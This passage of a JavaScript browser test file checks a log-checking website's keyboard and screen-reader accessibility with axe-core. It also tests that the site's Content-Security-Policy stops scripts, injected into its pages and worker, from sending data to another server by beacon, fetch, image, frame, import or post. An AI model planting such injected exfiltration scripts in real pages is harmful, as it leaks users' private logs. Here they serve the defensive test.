    // Only with the keyboard: the button keeps the focus, and then the page says that it is sent.
    await open(tea, wallet("0x89"));
    await run(`document.querySelector(".wallet summary").focus()`);
    await press("Tab");
    assert.equal(await run("document.activeElement.id"), "button");
    await press("Enter");
    await until(`document.activeElement.id === "title"`);
    assert.deepEqual(await calls(), [WHO, WHERE, sending(all)]);
  });
});

// axe-core knows the rules for people who use a keyboard or a screen reader, or who can't see
// well: https://github.com/dequelabs/axe-core. It can't find everything, so also try a new page
// yourself, with only the Tab key.
const PAGES = {
  "/": "true", "/errors/": "true", "/security/": "true", "/errors/php/laravel/missing-app-key/": "true", "/updates/laravel-13/": "true", "/updates/tailwind-4/": "true",
  "/malware/": "true",
  // With a payment, and with a link that has none
  "/pay/": '(location.hash ||= "#polygon-usdt-0.248859", document.getElementById("button").checkVisibility())', "/ckb/pay/": "true",
  "/security/js/node/sql-injection/": "true", "/news/": "true", "/install/": "true", "/contribute/": "true", "/donate/": "true", "/privacy/": "true", "/404.html": "true",
  "/check/?example": 'document.querySelector("#top.done")', // wait until the example is there
  "/share/?example": '!document.getElementById("fixes").hidden',
  // With the first error of a long log
  "/?example": '(text.value || (text.value = "ok\\n".repeat(50) + "TypeError: x is not a function\\n", text.dispatchEvent(new Event("input")))) && document.querySelector(".lines .main")',
  // With the window, at the name and at the address
  "/ckb/donate/": 'document.querySelector("#gift button").click() ?? document.getElementById("without").checkVisibility() ? true : document.querySelector("#amount button").click()',
  "/ar/donate/": '(document.getElementById("pay").open || document.querySelector("#gift button").click(), document.getElementById("send").checkVisibility() || (document.querySelector("#amount button").click(), document.getElementById("without").click()), true)',
  // From right to left, and with a menu for the languages
  "/ar/": "true", "/ar/errors/": "true", "/ar/check/?example": 'document.querySelector("#top.done")',
};
test("everybody can use the pages", { skip, concurrency: 3 }, async (t) => {
  const axe = readFileSync(createRequire(import.meta.url).resolve("axe-core/axe.min.js"), "utf8").replaceAll("</script", "<\\/script");
  const look = async (page, ready, dark) => {
    const script = `
      const wait = () => new Promise((done) => setTimeout(done, 100));
      while (!(${ready})) await wait();
      for (const more of document.querySelectorAll("details")) more.open = true;
      await document.fonts.ready;
      await wait();
      const { violations } = await axe.run(document, { resultTypes: ["violations"] });
      const problems = violations.filter(({ impact }) => impact === "serious" || impact === "critical")
        .map(({ id, help, nodes }) => ({ id, help, places: nodes.map((node) => node.html.slice(0, 200) + ": " + node.failureSummary) }));
      await fetch("/told", { method: "POST", body: JSON.stringify({ problems, dark: matchMedia("(prefers-color-scheme: dark)").matches }) });`;
    const seen = await visit(page, (name, data) => (name !== page.replace("?example", "") ? data : data
      .replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "")
      .replaceAll('"https://oopsdex.com/', '"/') // the page for wrong addresses has full links, also to its style
      .replace("</body>", () => `<script>${axe}</script><script type="module">${script}</script></body>`)),
    [`--blink-settings=preferredColorScheme=${dark ? 0 : 1}`]);
    assert.deepEqual(seen, { problems: [], dark });
  };
  await Promise.all(Object.entries(PAGES).flatMap(([page, ready]) =>
    [false, true].map((dark) => t.test(`${page} ${dark ? "dark" : "light"}`, () => look(page, ready, dark)))));
});

test("nothing can be sent to another website", { skip }, async () => {
  let got = [];
  const other = await listen((request, response) => {
    got.push(request.url.slice(1));
    response.setHeader("Access-Control-Allow-Origin", "*");
    response.setHeader("Content-Type", "text/javascript");
    response.end();
  });
  // share/ and the start page use the same worker. People trust them with their logs.
  // The search box of every page says that nothing is sent, so the start page is here too.
  const attack = (page, script, policy) => visit(page, (name, data) => {
    if (name === "/check/worker.js") return `(async () => { ${escape("worker", other.address)} postMessage({ ready: true }); })();`;
    if (name === script) return `${data}\n (async () => { ${page === "/" ? `const { ready } = (await import("./check/program.js")).startProgram(""); await ready;` : "await ready;"} ${escape("page", other.address)} fetch("/told", { method: "POST", body: "{}" }); })();`;
    if (name === page) return policy ? data : withoutPolicy(data);
    return data;
  });
  try {
    for (const [page, script] of [["/check/", "/check/report.js"], ["/share/", "/check/share.js"], ["/", "/page.js"]]) {
      got = [];
      await attack(page, script, true);
      assert.deepEqual(got, [], page);

      // Without the policy, all of them get out. Otherwise this test would prove nothing.
      await attack(page, script, false);
      assert.deepEqual([...new Set(got)].sort(), ["page-beacon", "page-fetch", "page-frame", "page-image", "page-import.js", "page-post",
        "worker-fetch", "worker-import.js", "worker-post"], page);
    }
  } finally {
    other.server.close();
  }
});
